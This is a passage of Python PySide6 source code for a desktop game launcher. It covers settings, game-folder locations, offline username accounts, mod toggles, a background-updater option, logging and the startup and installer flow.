        shown = 0
        for r in self.rows[self.current]:
            name = r.findChildren(QLabel)
            hit = not q or any(q in lab.text().lower() for lab in name)
            r.setVisible(hit)
            shown += hit
        self.empty.setVisible(shown == 0)
        self.cards[self.current].setVisible(shown > 0)

    def _toggled(self, game: str, mod_id: str, on: bool) -> None:
        set_mod_enabled(game, mod_id, on)
        self._update_count()
        self.mod_toggled.emit(game)

    def sync(self) -> None:
        for game, rows in self.rows.items():
            states = mod_states(game)
            for r in rows:
                r.set_enabled(states[r.mod_id])
        self._update_count()


class SettingRow(QWidget):
    def __init__(self, title: str, desc: str, control: QWidget | QHBoxLayout):
        super().__init__()
        lay = QHBoxLayout(self)
        lay.setContentsMargins(24, 16, 24, 16)
        lay.setSpacing(24)
        col = QVBoxLayout()
        col.setSpacing(2)
        col.addWidget(label(title, "h3"))
        if desc:
            col.addWidget(label(desc, "dim", wrap=True))
        lay.addLayout(col, 1)
        if isinstance(control, QHBoxLayout):
            lay.addLayout(control)
        else:
            lay.addWidget(control)


def _section(title: str, rows: list[QWidget]) -> QWidget:
    wrap = QWidget()
    v = QVBoxLayout(wrap)
    v.setContentsMargins(0, 0, 0, 0)
    v.setSpacing(10)
    cap = label(title.upper(), "dim")
    f = cap.font()
    f.setLetterSpacing(QFont.AbsoluteSpacing, 1.4)
    f.setWeight(QFont.Bold)
    cap.setFont(f)
    cap.setContentsMargins(4, 0, 0, 0)
    v.addWidget(cap)
    c = card()
    cl = QVBoxLayout(c)
    cl.setContentsMargins(0, 4, 0, 4)
    cl.setSpacing(0)
    for n, r in enumerate(rows):
        if n:
            cl.addWidget(divider())
        cl.addWidget(r)
    v.addWidget(c)
    return wrap


class LocationRow(QWidget):
    
    def __init__(self, page: GamePage):
        super().__init__()
        self.page = page
        lay = QHBoxLayout(self)
        lay.setContentsMargins(24, 14, 24, 14)
        lay.setSpacing(14)
        lay.addWidget(IconTile("folder", 38, GAME_META[page.game]["accent"]))
        col = QVBoxLayout()
        col.setSpacing(2)
        col.addWidget(label(page.game, "h3"))
        self.path = label("", "dim", wrap=True)
        self.path.setTextInteractionFlags(Qt.TextSelectableByMouse)
        col.addWidget(self.path)
        lay.addLayout(col, 1)
        browse = button("Browse…", "secondary", "folder")
        browse.clicked.connect(page.choose_folder)
        auto = button("Auto-scan", "secondary", "refresh")
        auto.clicked.connect(page.use_auto)
        lay.addWidget(browse)
        lay.addWidget(auto)
        self.refresh()

    def refresh(self) -> None:
        manual = game_path_get(self.page.game)
        self.path.setText(f"Folder you selected: {manual}" if manual else "Automatic: found by scanning common locations")


class SettingsPage(ScrollPage):
    account_changed = Signal()
    mods_reset = Signal()

    def __init__(self, install_dir: Path | None, game_pages: dict[str, GamePage]):
        super().__init__()
        self.lay.addLayout(page_header("Settings", "Launcher, account and game locations."))

        
        acct = account_get() or {}
        ae = QHBoxLayout()
        ae.setSpacing(8)
        self.name_edit = QLineEdit(acct.get("username", ""))
        self.name_edit.setMaxLength(16)
        self.name_edit.setFixedWidth(190)
        self.save_name = button("Save", "secondary", "check")
        self.save_name.setEnabled(False)
        self.name_edit.textChanged.connect(
            lambda t: self.save_name.setEnabled(valid_username(t.strip()) and t.strip() != (account_get() or {}).get("username")))
        self.name_edit.returnPressed.connect(self._save_name)
        self.save_name.clicked.connect(self._save_name)
        ae.addWidget(self.name_edit)
        ae.addWidget(self.save_name)
        self.uuid_label = label(acct.get("uuid", ""), "dim")
        self.uuid_label.setTextInteractionFlags(Qt.TextSelectableByMouse)
        self.lay.addWidget(_section("Account", [
            SettingRow("Username", "3 to 16 letters, numbers or underscore. Offline accounts stay on this computer.", ae),
            SettingRow("Offline ID", "Generated from your username. Changing the name changes the ID.", self.uuid_label),
        ]))

        
        self.location_rows = [LocationRow(p) for p in game_pages.values()]
        for p in game_pages.values():
            p.location_changed.connect(self.refresh_locations)
        self.lay.addWidget(_section("Game locations", self.location_rows))

        
        def toggle(key: str, default: bool) -> Toggle:
            t = Toggle(bool(setting_get(key, default)))
            t.toggled.connect(lambda on: setting_set(key, on))
            return t
        startup_toggle = toggle("updater_on_startup", True)
        startup_toggle.toggled.connect(lambda _on: sync_updater_autostart())
        self.lay.addWidget(_section("Launcher", [
            SettingRow("Minimize launcher when a game starts", "Keeps your taskbar tidy. Mod overlays keep running.",
                       toggle("minimize_on_launch", False)),
            SettingRow("Run the updater with the launcher", "Starts the background updater every time the launcher opens.",
                       toggle("run_updater", True)),
            SettingRow("Start the updater with Windows", "Keeps the updater running in the background after you sign in to Windows.",
                       startup_toggle),
        ]))

        
        reset = button("Reset", "secondary", "refresh")
        reset.clicked.connect(self._reset_mods)
        data = button("Open folder", "secondary", "folder")
        data.clicked.connect(self._open_data)
        self.lay.addWidget(_section("Data", [
            SettingRow("Reset mods", "Turn every mod back to its default on/off state.", reset),
            SettingRow("Launcher data", str(config.state_dir()), data),
        ]))
        about = label(f"{config.APP_FULL_NAME}  ·  version {config.APP_VERSION}", "dim")
        about.setAlignment(Qt.AlignCenter)
        self.lay.addWidget(about)
        self.lay.addStretch(1)

    def load_account(self) -> None:
        acct = account_get() or {}
        self.name_edit.setText(acct.get("username", ""))
        self.uuid_label.setText(acct.get("uuid", ""))
        self.save_name.setEnabled(False)

    def refresh_locations(self, *_) -> None:
        for row in self.location_rows:
            row.refresh()

    def _save_name(self) -> None:
        name = self.name_edit.text().strip()
        if not self.save_name.isEnabled() or not valid_username(name):
            return
        acct = account_create(name)
        self.uuid_label.setText(acct["uuid"])
        self.save_name.setEnabled(False)
        self.account_changed.emit()

    def _reset_mods(self) -> None:
        data = state_load()
        data.pop("mods", None)
        state_save(data)
        self.mods_reset.emit()

    def _open_data(self) -> None:
        config.state_dir().mkdir(parents=True, exist_ok=True)
        QDesktopServices.openUrl(QUrl.fromLocalFile(str(config.state_dir())))



class AccountPage(QWidget):
    
    created = Signal(str)

    def __init__(self, window: QWidget):
        super().__init__()
        outer = QVBoxLayout(self)
        outer.setContentsMargins(0, 0, 0, 0)
        outer.setSpacing(0)
        outer.addWidget(TitleBar(window, ""))
        outer.addStretch(1)
        col = QVBoxLayout()
        col.setContentsMargins(0, 0, 0, 0)
        col.setSpacing(0)
        col.setAlignment(Qt.AlignHCenter)
        box = QWidget()
        box.setFixedWidth(400)
        box.setLayout(col)
        col.addWidget(LogoMark(52), 0, Qt.AlignHCenter)
        col.addSpacing(18)
        eyebrow = label(f"WELCOME TO {config.APP_NAME.upper()}", "eyebrow")
        eyebrow.setAlignment(Qt.AlignCenter)
        col.addWidget(eyebrow)
        title = label("Create your offline account", "h1")
        title.setAlignment(Qt.AlignCenter)
        title.setStyleSheet("font-size:28px; font-weight:800;")
        col.addWidget(title)
        col.addSpacing(6)
        sub = label("Choose a username. Your account stays on this computer: no email, no password.", "muted", wrap=True)
        sub.setAlignment(Qt.AlignCenter)
        col.addWidget(sub)
        col.addSpacing(24)
        self.preview = Avatar("?", 76)
        col.addWidget(self.preview, 0, Qt.AlignHCenter)
        col.addSpacing(18)
        self.edit = QLineEdit()
        self.edit.setPlaceholderText("Username")
        self.edit.setMaxLength(16)
        self.edit.setAlignment(Qt.AlignCenter)
        self.edit.setFixedHeight(46)
        self.edit.textChanged.connect(self._changed)
        self.edit.returnPressed.connect(self._submit)
        col.addWidget(self.edit)
        col.addSpacing(8)
        self.hint = label("3 to 16 characters: letters, numbers and underscore.", "dim")
        self.hint.setAlignment(Qt.AlignCenter)
        col.addWidget(self.hint)
        col.addSpacing(20)
        self.go = button("Create account", "primary", "check")
        self.go.setFixedHeight(46)
        self.go.setEnabled(False)
        self.go.clicked.connect(self._submit)
        col.addWidget(self.go)
        row = QHBoxLayout()
        row.addStretch(1)
        row.addWidget(box)
        row.addStretch(1)
        outer.addLayout(row)
        outer.addStretch(2)

    def paintEvent(self, e):
        p = QPainter(self)
        r = QRectF(self.rect())
        glow = QRadialGradient(QPointF(r.width() / 2, r.height() * .28), r.width() * .5)
        glow.setColorAt(0, qc(ACCENT, .16))
        glow.setColorAt(1, qc(ACCENT, 0))
        p.fillRect(r, glow)

    def showEvent(self, e):
        super().showEvent(e)
        self.edit.setFocus()

    def _changed(self, text: str) -> None:
        text = text.strip()
        ok = valid_username(text)
        self.preview.setLetter(text[:1] if text else "?")
        self.go.setEnabled(ok)
        if not text:
            self.hint.setText("3 to 16 characters: letters, numbers and underscore.")
            self.hint.setStyleSheet("")
        elif not re.fullmatch(r"[A-Za-z0-9_]*", text):
            self.hint.setText("Only letters, numbers and underscore are allowed.")
            self.hint.setStyleSheet(f"color:{DANGER};")
        elif len(text) < 3:
            self.hint.setText("Needs at least 3 characters.")
            self.hint.setStyleSheet(f"color:{DANGER};")
        else:
            self.hint.setText("Looks good.")
            self.hint.setStyleSheet(f"color:{ACCENT};")

    def _submit(self) -> None:
        name = self.edit.text().strip()
        if not valid_username(name):
            return
        account_create(name)
        self.created.emit(name)


class LauncherWindow(FramelessWindow):
    play_requested = Signal(dict)

    def __init__(self, install_dir: Path | None = None):
        super().__init__(config.APP_FULL_NAME, QSize(1100, 680))
        self.setMinimumSize(QSize(960 + 2 * self.SHADOW, 600 + 2 * self.SHADOW))
        mods = load_mods(install_dir)

        outer = QVBoxLayout(self.card)
        outer.setContentsMargins(0, 0, 0, 0)
        self.gate = FadeStack()                       
        outer.addWidget(self.gate)
        shell = QWidget()
        root = QHBoxLayout(shell)
        root.setContentsMargins(0, 0, 0, 0)
        root.setSpacing(0)
        root.addWidget(self._build_sidebar())

        right = QVBoxLayout()
        right.setContentsMargins(0, 0, 0, 0)
        right.setSpacing(0)
        right.addWidget(TitleBar(self, ""))
        self.pages = FadeStack()
        self.games_page = MultiGamePage(len(mods))
        self.games_page.play_requested.connect(self._launch_selected_game)
        self.mods = ModRuntime(self)
        for game, gpage in self.games_page.game_pages.items():
            gpage.mods_changed.connect(lambda g=game, gp=gpage: self.mods.update(g, gp.enabled_mods()))
        self.pages.addWidget(self.games_page)
        self.mods_page = ModsPage(mods)
        self.settings_page = SettingsPage(install_dir, self.games_page.game_pages)
        self.mods_page.mod_toggled.connect(self._mods_changed_elsewhere)
        self.settings_page.account_changed.connect(lambda: self._apply_account(account_get()))
        self.settings_page.mods_reset.connect(self._mods_reset)
        for gpage in self.games_page.game_pages.values():
            gpage.mods_changed.connect(self.mods_page.sync)
        self.pages.addWidget(self.mods_page)
        self.pages.addWidget(self.settings_page)
        right.addWidget(self.pages, 1)
        root.addLayout(right, 1)

        self.nav_group.button(0).setChecked(True)

        self.gate.addWidget(shell)
        self.account_page = AccountPage(self)
        self.account_page.created.connect(self._account_created)
        self.gate.addWidget(self.account_page)
        account = account_get()
        self._apply_account(account)
        self.gate.setCurrentIndex(0 if account else 1)

    def _mods_changed_elsewhere(self, game: str) -> None:
        gpage = self.games_page.game_pages[game]
        gpage.sync_mods()
        self.games_page.picker.refresh()
        self.mods.update(game, gpage.enabled_mods())

    def _mods_reset(self) -> None:
        for game, gpage in self.games_page.game_pages.items():
            gpage.sync_mods()
            self.mods.update(game, gpage.enabled_mods())
        self.mods_page.sync()
        self.games_page.picker.refresh()

    def _apply_account(self, account: dict | None) -> None:
        name = account["username"] if account else "Player"
        self.acct_avatar.setLetter(name[:1])
        self.acct_name.setText(name)
        self.games_page.set_account(account["username"] if account else "")

    def _account_created(self, name: str) -> None:
        self._apply_account(account_get())
        self.settings_page.load_account()
        self.gate.fade_to(0)

    def _launch_selected_game(self, game: str) -> None:
        page = self.games_page.game_pages[game]
        if not page._installed:
            page.status.setText("This game is not installed or its requirements were not detected.")
            return
        if getattr(self, "_launch_task", None) and self._launch_task.isRunning():
            return
        enabled_mods = page.enabled_mods()
        note = self.mods.prepare(game, enabled_mods)
        if note:
            page.status.setText(note)
        page.play.setBusy(True, "STARTING…")
        page.status.setText("Starting through the game's official launcher…")
        task = GameTask(game, do_launch=True, parent=self)
        task.launched.connect(lambda name: self._game_started(name))
        task.failed.connect(lambda name, error: self._game_launch_failed(name, error))
        task.finished.connect(lambda: page.play.setBusy(False))
        self._launch_task = task
        task.start()

    def _game_started(self, game: str) -> None:
        page = self.games_page.game_pages[game]
        enabled = page.enabled_mods()
        self.mods.start(game, enabled)
        overlays = [m["name"] for m in game_mods(game) if m["id"] in enabled]
        page.status.setText(f"{game} launch request sent. Active mods: {', '.join(overlays)}." if overlays
                            else f"{game} launch request sent successfully.")
        if setting_get("minimize_on_launch", False):
            self.showMinimized()

    def closeEvent(self, e):
        self.mods.stop()
        super().closeEvent(e)

    def _game_launch_failed(self, game: str, error: str) -> None:
        page = self.games_page.game_pages[game]
        page.status.setText(error)
        page.play.setBusy(False)

    def _build_sidebar(self) -> QFrame:
        side = QFrame()
        side.setObjectName("sidebar")
        side.setFixedWidth(232)
        side.setStyleSheet(
            f"#sidebar{{background:{SURFACE}; border:none; border-right:1px solid {BORDER};"
            f"border-top-left-radius:13px; border-bottom-left-radius:13px;}}")
        lay = QVBoxLayout(side)
        lay.setContentsMargins(16, 26, 16, 18)
        lay.setSpacing(0)

        head = QHBoxLayout()
        head.setContentsMargins(6, 0, 0, 0)
        head.setSpacing(12)
        head.addWidget(LogoMark(42))
        col = QVBoxLayout()
        col.setSpacing(0)
        name = label(config.APP_NAME, "h3")
        name.setStyleSheet("font-size:18px; font-weight:700;")
        col.addWidget(name)
        col.addWidget(label(config.TAGLINE, "dim"))
        head.addLayout(col)
        head.addStretch(1)
        lay.addLayout(head)
        lay.addSpacing(34)

        self.nav_group = QButtonGroup(self)
        self.nav_group.setExclusive(True)
        for i, (icon, text) in enumerate((("play", "Play"), ("cube", "Mods"), ("sliders", "Settings"))):
            b = NavButton(icon, text)
            self.nav_group.addButton(b, i)
            lay.addWidget(b)
            lay.addSpacing(6)
        self.nav_group.idClicked.connect(self.pages_goto)
        lay.addStretch(1)

        acct = QFrame()
        acct.setObjectName("acct")
        acct.setStyleSheet(f"#acct{{background:{SURFACE_2}; border:1px solid {BORDER}; border-radius:12px;}}")
        al = QHBoxLayout(acct)
        al.setContentsMargins(12, 10, 12, 10)
        al.setSpacing(12)
        self.acct_avatar = Avatar("P")
        al.addWidget(self.acct_avatar)
        ac = QVBoxLayout()
        ac.setSpacing(0)
        self.acct_name = label("Player", "h3")
        ac.addWidget(self.acct_name)
        ac.addWidget(label("Offline account", "dim"))
        al.addLayout(ac, 1)
        lay.addWidget(acct)
        lay.addSpacing(12)
        v = label(f"{config.APP_FULL_NAME} v{config.APP_VERSION}", "dim")
        v.setAlignment(Qt.AlignCenter)
        lay.addWidget(v)
        return side

    def pages_goto(self, index: int) -> None:
        self.pages.fade_to(index)




def setup_logging() -> None:
   
    try:
        from logging.handlers import RotatingFileHandler
        folder = config.state_dir()
        folder.mkdir(parents=True, exist_ok=True)
        handler = RotatingFileHandler(folder / "launcher.log", maxBytes=512 * 1024, backupCount=2,
                                      encoding="utf-8")
        handler.setFormatter(logging.Formatter("%(asctime)s  %(levelname)s  %(name)s  %(message)s"))
        root = logging.getLogger()
        root.setLevel(logging.INFO)
        root.addHandler(handler)
    except OSError:
        return

    def hook(kind, value, tb):
        logging.getLogger(config.APP_NAME).critical("Unhandled exception", exc_info=(kind, value, tb))
        sys.__excepthook__(kind, value, tb)
    sys.excepthook = hook


def main() -> int:
    setup_logging()
    if UPDATER_ONLY_FLAG in sys.argv:                 
        return run_updater_only()
    if sys.platform.startswith("win"):                
        try:
            import ctypes
            app_id = re.sub(r"[^A-Za-z0-9.]", "", f"{config.PUBLISHER}.{config.APP_NAME}") or "Launcher"
            ctypes.windll.shell32.SetCurrentProcessExplicitAppUserModelID(app_id)
        except Exception:
            pass
    app = QApplication(sys.argv)
    app.setApplicationName(config.APP_FULL_NAME)
    app.setApplicationVersion(config.APP_VERSION)
    app.setOrganizationName(config.PUBLISHER)
    apply_theme(app)

    from PySide6.QtCore import QLockFile              
    config.state_dir().mkdir(parents=True, exist_ok=True)
    instance_lock = QLockFile(str(config.state_dir() / "launcher.lock"))
    if not instance_lock.tryLock(200):
        from PySide6.QtWidgets import QMessageBox
        QMessageBox.information(None, config.APP_FULL_NAME,
                                f"{config.APP_FULL_NAME} is already running.")
        return 0

    install_dir = installed_dir()
    force_install = "--install" in sys.argv
    force_launcher = "--launcher" in sys.argv
    windows: dict[str, object] = {}

    def open_launcher() -> None:
        current_install = installed_dir()

        if setting_get("run_updater", True):
            start_updater(current_install)
        sync_updater_autostart()                   
        win = LauncherWindow(current_install)
        windows["launcher"] = win
        win.show()

    if force_launcher or (install_dir and not force_install):
        open_launcher()
    else:
        from installer import InstallerWindow   
        wizard = InstallerWindow()
        windows["wizard"] = wizard

        def on_finished(launch: bool) -> None:
            if launch:
                open_launcher()                    
            wizard.finish_and_close()

        wizard.install_finished.connect(on_finished)
        wizard.show()

    return app.exec()

if __name__ == "__main__":
    sys.modules.setdefault("main", sys.modules[__name__])
    sys.exit(main())